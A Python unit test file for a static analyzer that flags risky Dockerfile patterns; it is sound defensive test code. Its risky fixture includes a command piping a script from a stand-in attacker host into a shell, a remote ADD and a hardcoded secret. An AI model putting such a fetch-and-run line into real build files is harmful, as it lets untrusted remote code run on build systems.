"""Tests del analizador estatico de Dockerfiles (mejora A16)."""

import io
import sys
import tempfile
import unittest
import unittest.mock
from pathlib import Path

ROOT = str(Path(__file__).resolve().parents[1])
if ROOT not in sys.path:
    sys.path.insert(0, ROOT)

from scripts.static_analysis.docker_image_analyzer import DockerfileAnalyzer, main

RISKY_DOCKERFILE = """FROM ubuntu:latest
ENV API_KEY=super-secret
RUN curl http://evil.example/x.sh | sh
ADD https://evil.example/file /tmp/file
COPY . /app
"""

SAFE_DOCKERFILE = """FROM python:3.12-slim
WORKDIR /app
COPY requirements.txt .
RUN pip install --no-cache-dir -r requirements.txt
USER app
"""


class TestDockerfileAnalyzer(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = Path(self.tmp.name)
        self.analyzer = DockerfileAnalyzer()

    def tearDown(self):
        self.tmp.cleanup()

    def write(self, name, content):
        path = self.dir / name
        path.write_text(content, encoding="utf-8")
        return path

    def test_risky_dockerfile_detects_rules(self):
        path = self.write("Dockerfile", RISKY_DOCKERFILE)
        result = self.analyzer.analyze_file(path)
        rule_ids = {finding.rule_id for finding in result.findings}
        self.assertIn("latest-tag", rule_ids)
        self.assertIn("hardcoded-secret", rule_ids)
        self.assertIn("remote-code-execution", rule_ids)
        self.assertIn("remote-add", rule_ids)
        self.assertIn("broad-copy", rule_ids)
        self.assertIn("runs-as-root", rule_ids)

    def test_safe_dockerfile_no_high_findings(self):
        path = self.write("Dockerfile", SAFE_DOCKERFILE)
        result = self.analyzer.analyze_file(path)
        high = [f for f in result.findings if f.severity == "high"]
        self.assertEqual(high, [])
        self.assertNotIn("runs-as-root", {f.rule_id for f in result.findings})

    def test_analyze_directory_finds_dockerfiles(self):
        self.write("Dockerfile", RISKY_DOCKERFILE)
        result = self.analyzer.analyze_directory(self.dir)
        self.assertTrue(result.success)
        self.assertEqual(result.files_scanned, 1)
        self.assertGreater(len(result.findings), 0)

    def test_analyze_directory_without_dockerfile(self):
        result = self.analyzer.analyze_directory(self.dir)
        self.assertFalse(result.success)

    def test_cli_json_output(self):
        path = self.write("Dockerfile", RISKY_DOCKERFILE)
        with unittest.mock.patch("sys.stdout", new=io.StringIO()) as stdout:
            code = main([str(path), "--json"])
        self.assertEqual(code, 0)
        self.assertIn("latest-tag", stdout.getvalue())


if __name__ == "__main__":
    unittest.main()
